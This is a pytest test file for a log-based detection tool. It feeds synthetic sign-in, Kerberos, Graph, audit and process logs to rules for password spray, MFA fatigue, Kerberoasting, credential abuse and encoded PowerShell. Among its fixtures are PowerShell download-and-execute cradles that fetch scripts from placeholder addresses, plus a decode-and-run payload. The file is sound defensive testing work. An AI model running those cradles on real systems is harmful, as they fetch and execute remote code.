"""Distributed spray, AES Kerberoasting, short MFA fatigue, narrow Graph enumeration,
federated credentials, encoded PowerShell, and app use after a credential change.

Each attack has a benign look-alike that must stay quiet. Every value is invented.
"""

from __future__ import annotations

import base64
import json
from datetime import datetime, timedelta
from pathlib import Path

import pytest

from tracewright.detect.native import decode_encoded_command, encoded_powershell_reasons
from tracewright.detect.run import StoredAlert, packaged_rules_dir, run_detections
from tracewright.ingest.run import ingest_paths
from tracewright.store import CaseStore

DAY = datetime(2026, 12, 7, 0, 0, 0)
APP = "00000000-0000-4000-8000-00000000aaaa"


def _iso(value: datetime) -> str:
    return value.strftime("%Y-%m-%dT%H:%M:%S.%f") + "0Z"


def _write(path: Path, rows: list[dict]) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("".join(json.dumps(row) + "\n" for row in rows), encoding="utf-8")


def _signin(when: datetime, upn: str, ip: str, code: str) -> dict:
    return {
        "TimeGenerated": _iso(when),
        "OperationName": "Sign-in activity",
        "Category": "SignInLogs",
        "ResultType": code,
        "UserPrincipalName": upn,
        "IPAddress": ip,
        "AppDisplayName": "Office 365",
    }


def _sp_signin(when: datetime, name: str, ip: str) -> dict:
    return {
        "TimeGenerated": _iso(when),
        "OperationName": "Sign-in activity",
        "Category": "ServicePrincipalSignInLogs",
        "ResultType": "0",
        "ServicePrincipalName": name,
        "ServicePrincipalId": f"sp-{name}",
        "AppId": f"sp-{name}",
        "IPAddress": ip,
        "ResourceDisplayName": "Microsoft Graph",
    }


def _audit(
    when: datetime, operation: str, actor: str, ip: str | None, target: dict, *, app_actor: bool = False
) -> dict:
    initiated = (
        {"app": {"displayName": actor}} if app_actor else {"user": {"userPrincipalName": actor, "ipAddress": ip or ""}}
    )
    return {
        "TimeGenerated": _iso(when),
        "OperationName": operation,
        "Category": "ApplicationManagement",
        "Result": "success",
        "LoggedByService": "Core Directory",
        "InitiatedBy": initiated,
        "TargetResources": [target],
    }


def _ticket(when: datetime, requester: str, service: str) -> dict:
    return {
        "TimeGenerated": _iso(when),
        "EventID": 4769,
        "Computer": "DC01",
        "Channel": "Security",
        "TargetUserName": f"{requester}@EXAMPLE.TEST",
        "ServiceName": service,
        "TicketEncryptionType": "0x12",
        "IpAddress": "::ffff:10.1.2.3",
        "Status": "0x0",
    }


def _graph(when: datetime, method: str, path: str, ip: str, oid: str = "oid-reader", status: int = 200) -> dict:
    return {
        "TimeGenerated": _iso(when),
        "RequestMethod": method,
        "RequestUri": f"https://graph.microsoft.com/v1.0{path}",
        "ResponseStatusCode": status,
        "IpAddress": ip,
        "UserId": oid,
        "AppId": APP,
    }


def _encode(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode()


def _process(when: datetime, host: str, command: str, parent: str) -> dict:
    return {
        "Timestamp": _iso(when),
        "DeviceName": host,
        "ActionType": "ProcessCreated",
        "AccountName": "someone",
        "FileName": "powershell.exe",
        "ProcessCommandLine": command,
        "InitiatingProcessFileName": parent,
    }


def _by(alerts: list[StoredAlert], analytic: str) -> list[StoredAlert]:
    return [alert for alert in alerts if alert.analytic_id == analytic]


def _values(alert: StoredAlert, kind: str) -> set[str]:
    return {entity.value for entity in alert.entities if entity.type == kind}


def _all(alerts: list[StoredAlert], analytic: str, kind: str) -> set[str]:
    return {value for alert in _by(alerts, analytic) for value in _values(alert, kind)}


@pytest.fixture(scope="module")
def case(tmp_path_factory: pytest.TempPathFactory) -> tuple[list[StoredAlert], Path]:
    logs = tmp_path_factory.mktemp("logs")
    signins: list[dict] = []
    # Day 0: spray from 6 public addresses, 4 accounts each, one attempt per account.
    for index in range(24):
        when = DAY + timedelta(hours=10, minutes=3 * index)
        signins.append(_signin(when, f"victim{index}@example.test", f"203.0.113.{10 + index % 6}", "50126"))
    # Day 1: 30 people each fail once from their own phone address, then sign in from home.
    for index in range(30):
        when = DAY + timedelta(days=1, hours=10, minutes=2 * index)
        signins.append(_signin(when, f"phone{index}@example.test", f"2001:db8:1::{index + 1:x}", "50126"))
        signins.append(_signin(when + timedelta(minutes=1), f"phone{index}@example.test", "198.51.100.7", "0"))
    # Day 2: the same spray shape from private addresses is left to per-address analytics.
    for index in range(24):
        when = DAY + timedelta(days=2, hours=10, minutes=3 * index)
        signins.append(_signin(when, f"inside{index}@example.test", f"10.9.0.{10 + index % 6}", "50126"))
    # MFA: three denials then approval from the same address is fatigue.
    for index in range(3):
        signins.append(
            _signin(DAY + timedelta(hours=3, minutes=2 * index), "tired@example.test", "203.0.113.40", "500121")
        )
    signins.append(_signin(DAY + timedelta(hours=3, minutes=8), "tired@example.test", "203.0.113.40", "0"))
    # Three denials from a new address, then a sign-in from another one: the attacker rotated proxies.
    for index in range(3):
        signins.append(
            _signin(DAY + timedelta(hours=5, minutes=2 * index), "denier@example.test", "203.0.113.41", "500121")
        )
    signins.append(_signin(DAY + timedelta(hours=5, minutes=8), "denier@example.test", "198.51.100.8", "0"))
    # Two missed prompts then approval.
    for index in range(2):
        signins.append(
            _signin(DAY + timedelta(hours=6, minutes=index), "missed@example.test", "198.51.100.9", "500121")
        )
    signins.append(_signin(DAY + timedelta(hours=6, minutes=3), "missed@example.test", "198.51.100.9", "0"))
    # The office address has successful sign-ins on several days before the export on day 4.
    for day in range(4):
        signins.append(_signin(DAY + timedelta(days=day, hours=14), "admin@example.test", "192.0.2.10", "0"))
    _write(logs / "SigninLogs.jsonl", signins)

    tickets = [_ticket(DAY + timedelta(hours=9, seconds=5 * i), "roaster", f"svc_db{i:02d}") for i in range(11)]
    tickets += [_ticket(DAY + timedelta(hours=11, seconds=5 * i), "client", f"svc_web{i:02d}") for i in range(9)]
    _write(logs / "SecurityEvent.jsonl", tickets)

    graph: list[dict] = []
    # Two object types read 210 times from a new address.
    for index in range(210):
        when = DAY + timedelta(days=3, hours=2, seconds=4 * index)
        graph.append(_graph(when, "GET", "/users" if index % 2 else "/groups/g1/members", "203.0.113.50", "oid-thief"))
    # The same export from the office.
    for index in range(210):
        when = DAY + timedelta(days=4, hours=15, seconds=4 * index)
        graph.append(_graph(when, "GET", "/users" if index % 2 else "/groups", "192.0.2.10", "oid-admin"))
    # 150 reads of two types: below the two-type threshold.
    for index in range(150):
        when = DAY + timedelta(days=5, hours=15, seconds=4 * index)
        graph.append(_graph(when, "GET", "/users" if index % 2 else "/groups", "203.0.113.51", "oid-light"))
    graph.append(
        _graph(
            DAY + timedelta(hours=7),
            "POST",
            "/applications/a1/federatedIdentityCredentials",
            "203.0.113.60",
            status=201,
        )
    )
    graph.append(
        _graph(
            DAY + timedelta(hours=8),
            "POST",
            "/applications/a2/federatedIdentityCredentials",
            "203.0.113.61",
            status=403,
        )
    )
    _write(logs / "MicrosoftGraphActivityLogs.jsonl", graph)

    federated = {
        "type": "Application",
        "displayName": "Expense Reports",
        "modifiedProperties": [{"displayName": "FederatedIdentityCredentials", "newValue": "subject-value-not-stored"}],
    }
    renamed = {
        "type": "Application",
        "displayName": "Expense Reports",
        "modifiedProperties": [{"displayName": "DisplayName", "newValue": "Expenses"}],
    }
    audits = [
        _audit(DAY + timedelta(hours=12), "Update application", "attacker@example.test", "203.0.113.62", federated),
        _audit(DAY + timedelta(hours=13), "Update application", "owner@example.test", "192.0.2.10", renamed),
        # A person adds a secret to an app that then signs in from a new address.
        _audit(
            DAY + timedelta(days=2, hours=1),
            "Update application - Certificates and secrets management",
            "attacker@example.test",
            "203.0.113.70",
            {"type": "Application", "displayName": "reporting"},
        ),
        # The pipeline rotates another app's secret; that app later moves address.
        _audit(
            DAY + timedelta(days=2, hours=1),
            "Update application - Certificates and secrets management",
            "deploy-pipeline",
            None,
            {"type": "Application", "displayName": "billing"},
            app_actor=True,
        ),
    ]
    _write(logs / "AuditLogs.jsonl", audits)

    sp = [
        _sp_signin(DAY + timedelta(hours=h), name, "192.0.2.50")
        for h in range(0, 24, 3)
        for name in ("reporting", "billing", "quiet")
    ]
    sp += [_sp_signin(DAY + timedelta(days=2, hours=3 + i), "reporting", "203.0.113.71") for i in range(3)]
    sp += [_sp_signin(DAY + timedelta(days=2, hours=3 + i), "reporting", "192.0.2.50") for i in range(3)]
    sp += [_sp_signin(DAY + timedelta(days=3, hours=1 + i), "billing", "192.0.2.58") for i in range(3)]
    # A new address with no credential change before it.
    sp += [_sp_signin(DAY + timedelta(days=3, hours=1 + i), "quiet", "192.0.2.59") for i in range(3)]
    _write(logs / "AADServicePrincipalSignInLogs.jsonl", sp)

    cradle = _encode("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.80/a.ps1')")
    inventory = _encode("Get-CimInstance Win32_OperatingSystem | Select Caption")
    version = _encode("Invoke-WebRequest -Uri https://intranet.example.test/v.json -UseBasicParsing")
    processes = [
        _process(DAY + timedelta(hours=9), "ws1", f"powershell.exe -nop -enc {cradle}", "cmd.exe"),
        _process(DAY + timedelta(hours=9, minutes=5), "ws1", f"powershell.exe -nop -enc {cradle}", "cmd.exe"),
        _process(DAY + timedelta(hours=9), "ws2", f"powershell -e {inventory}", "WINWORD.EXE"),
        _process(
            DAY + timedelta(hours=9),
            "ws3",
            f"powershell.exe -EncodedCommand {inventory}",
            "IntuneManagementExtension.exe",
        ),
        _process(
            DAY + timedelta(hours=9), "ws4", f"powershell.exe -NonInteractive -EncodedCommand {version}", "CcmExec.exe"
        ),
        _process(DAY + timedelta(hours=9), "ws5", f"powershell.exe -w hidden -ec {version}", "cmd.exe"),
    ]
    _write(logs / "DeviceProcessEvents.jsonl", processes)

    db = tmp_path_factory.mktemp("case") / "case.duckdb"
    store = CaseStore(db)
    ingest_paths(store, [logs])
    report, alerts = run_detections(store, packaged_rules_dir())
    store.close()
    assert report.rule_errors == []
    return alerts, db


@pytest.fixture(scope="module")
def detected(case: tuple[list[StoredAlert], Path]) -> list[StoredAlert]:
    return case[0]


def test_distributed_spray_lists_every_address(detected: list[StoredAlert]) -> None:
    sprays = _by(detected, "TW-SPRAY-005")
    assert len(sprays) == 1
    assert _values(sprays[0], "ip") == {f"203.0.113.{10 + index}" for index in range(6)}


def test_distributed_spray_ignores_single_failures_and_private_addresses(detected: list[StoredAlert]) -> None:
    addresses = _all(detected, "TW-SPRAY-005", "ip")
    assert not any(address.startswith("2001:db8:1::") for address in addresses)
    assert not any(address.startswith("10.9.0.") for address in addresses)


def test_aes_kerberoasting_needs_ten_services_without_history(detected: list[StoredAlert]) -> None:
    # Every ticket in this case is on one day, so there is no routine to compare against.
    users = _all(detected, "TW-KERB-001", "user")
    assert "roaster" in users
    assert "client" not in users


def test_three_mfa_failures_from_a_new_address_then_a_sign_in(detected: list[StoredAlert]) -> None:
    users = _all(detected, "TW-MFA-001", "user")
    assert "tired@example.test" in users
    assert "denier@example.test" in users
    assert "missed@example.test" not in users


def test_two_type_graph_enumeration_and_office_severity(detected: list[StoredAlert]) -> None:
    by_ip = {ip: alert for alert in _by(detected, "TW-GRAPH-002") for ip in _values(alert, "ip")}
    assert by_ip["203.0.113.50"].severity == "high"
    assert by_ip["192.0.2.10"].severity == "medium"
    assert "203.0.113.51" not in by_ip


def test_federated_credential_from_graph_and_audit(detected: list[StoredAlert]) -> None:
    alerts = _by(detected, "TW-APP-001")
    assert _all(detected, "TW-APP-001", "ip") == {"203.0.113.60", "203.0.113.62"}
    assert all(alert.severity == "high" for alert in alerts)


def test_modified_property_names_are_kept_without_values(case: tuple[list[StoredAlert], Path]) -> None:
    store = CaseStore(case[1])
    rows = store.execute(
        "SELECT extra FROM events WHERE event_action = 'Update application' ORDER BY event_time"
    ).fetchall()
    store.close()
    extras = [json.loads(row[0]) for row in rows]
    assert extras[0]["ModifiedProperties"] == "FederatedIdentityCredentials"
    assert extras[1]["ModifiedProperties"] == "DisplayName"
    assert not any("subject-value-not-stored" in row[0] for row in rows)


def test_app_new_address_after_credential_change(detected: list[StoredAlert]) -> None:
    by_app = {app: alert for alert in _by(detected, "TW-APP-002") for app in _values(alert, "user")}
    assert set(by_app) == {"reporting", "billing"}
    assert by_app["reporting"].severity == "high"
    assert _values(by_app["reporting"], "ip") == {"203.0.113.71"}
    assert by_app["billing"].severity == "medium"


def test_encoded_powershell_alerts(detected: list[StoredAlert]) -> None:
    alerts = _by(detected, "TW-PS-001")
    hosts = {value for alert in alerts for value in _values(alert, "host")}
    assert hosts == {"ws1", "ws2", "ws5"}
    ws1 = [alert for alert in alerts if "ws1" in _values(alert, "host")]
    assert len(ws1) == 1
    assert ws1[0].evidence_count == 2


@pytest.mark.parametrize(
    ("flag", "expected"),
    [("-EncodedCommand", True), ("-enc", True), ("-e", True), ("-ec", True), ("/en", True), ("-ex", False)],
)
def test_decode_accepts_powershell_flag_prefixes(flag: str, expected: bool) -> None:
    command = f"powershell.exe {flag} {_encode('Get-Date')}"
    assert (decode_encoded_command(command) == "Get-Date") is expected


def test_decode_rejects_unreadable_payloads() -> None:
    assert decode_encoded_command("powershell.exe -enc notbase64!!") is None
    assert decode_encoded_command("powershell.exe -enc QUJD") is None
    assert decode_encoded_command("powershell.exe -ExecutionPolicy Unrestricted -File a.ps1") is None


def test_encoded_powershell_reasons() -> None:
    cradle = f"powershell -enc {_encode('iex (iwr http://203.0.113.9/x)')}"
    assert encoded_powershell_reasons(cradle, "explorer.exe") == ["downloads and runs code"]
    second = f"powershell -enc {_encode('$b=[Convert]::FromBase64String($p); iex $b')}"
    assert encoded_powershell_reasons(second, None) == ["decodes and runs a second payload"]
    plain = f"powershell -enc {_encode('Get-Process')}"
    assert encoded_powershell_reasons(plain, "C:\\Program Files\\Microsoft Office\\EXCEL.EXE") == [
        "started by excel.exe"
    ]
    assert encoded_powershell_reasons(plain, "explorer.exe") == []
